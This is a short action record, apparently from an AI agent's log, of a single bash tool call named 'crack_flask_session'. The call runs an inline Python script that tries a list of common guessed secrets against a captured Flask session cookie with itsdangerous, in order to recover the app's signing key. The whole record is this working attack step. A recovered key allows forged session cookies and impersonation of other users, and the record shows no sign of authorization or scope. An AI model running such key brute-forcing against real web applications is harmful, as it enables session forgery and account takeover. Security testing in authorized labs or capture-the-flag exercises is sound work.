# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'EOF'\nimport itsdangerous, json\ns = 'eyJ1c2VyX2lkIjoxMDAzMn0.aw2gsw.rSig80k2_FKWNc3COG97XrzuOj4'\nwords = ['secret','secret_key','dev','development','password','supersecret','trading','trading_platform','platform','flask','key','admin','test','123456','flag','changeme','mysecret','session','app','stock','stocks','finance','money','letmein','qwerty','hunter2','iloveyou','welcome','abc123','secret!','s3cr3t','super_secret','thisisasecret','hardtofind','gimme','yaklang','yakit']\nsigner = itsdangerous.URLSafeTimedSerializer\nfound = None\nfor w in words:\n    try:\n        val = signer(w).loads(s, max_age=10**9)\n        found = (w, val); break\n    except Exception:\n        pass\nprint(found)\nEOF","timeout":30},"identifier":"crack_flask_session"}
```

